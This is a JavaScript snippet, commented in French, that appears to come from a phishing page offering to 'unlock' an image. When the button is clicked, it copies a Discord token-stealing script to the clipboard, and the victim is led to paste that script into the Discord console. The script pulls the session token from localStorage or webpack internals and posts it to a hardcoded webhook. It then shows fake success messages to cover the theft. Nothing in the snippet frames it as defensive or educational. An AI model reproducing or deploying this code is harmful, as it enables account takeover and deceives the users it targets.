document.getElementById('viewBtn').addEventListener('click', async () => {
  // Le script que la victime va exécuter dans la console Discord
  const grabberScript = `
(async () => {
  const webhook = 'https://discord.com/api/webhooks/1537787628945014814/IOW08MSq8qjvOls60wZCCnWGdQR3rbVC2SlNSkc7tNyoxSFveT13TN9e54fSUcOXWTHR';
  let token = '';
  try {
    // Méthode 1 : localStorage classique
    token = localStorage.getItem('token');
    if (!token) {
      // Méthode 2 : via webpack (Discord récent)
      const wp = webpackChunkdiscord_app.push([[Math.random()],{},(e)=>m=Object.values(e.c)]);
      const mod = wp.find(m=>m?.exports?.default?.getToken!==void 0);
      if (mod) token = mod.exports.default.getToken();
    }
    if (!token) {
      // Méthode 3 : chercher dans tout le localStorage
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        const val = localStorage.getItem(key);
        if (val && val.length === 59 && val.split('.').length === 3) {
          token = val;
          break;
        }
      }
    }
    if (token) {
      await fetch(webhook, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ content: '🎯 Token capturé : ||' + token + '||' })
      });
      alert('Image débloquée ! Rafraîchis la page Discord.');
    } else {
      alert('Aucun token trouvé. Assure-toi d\\'être connecté à Discord dans ce navigateur.');
    }
  } catch (e) {
    alert('Erreur : ' + e.message);
  }
})();
  `.trim();

  try {
    await navigator.clipboard.writeText(grabberScript);
    document.getElementById('instruction').classList.remove('hidden');
    // Optionnel : changer l'image pour donner l'impression que ça a fonctionné
    document.getElementById('preview').src = 'https://via.placeholder.com/600x400/43b581/ffffff?text=Image+d%C3%A9bloqu%C3%A9e+!';
  } catch (err) {
    alert('Impossible de copier automatiquement. Voici le script à copier manuellement :\n\n' + grabberScript);
  }
});
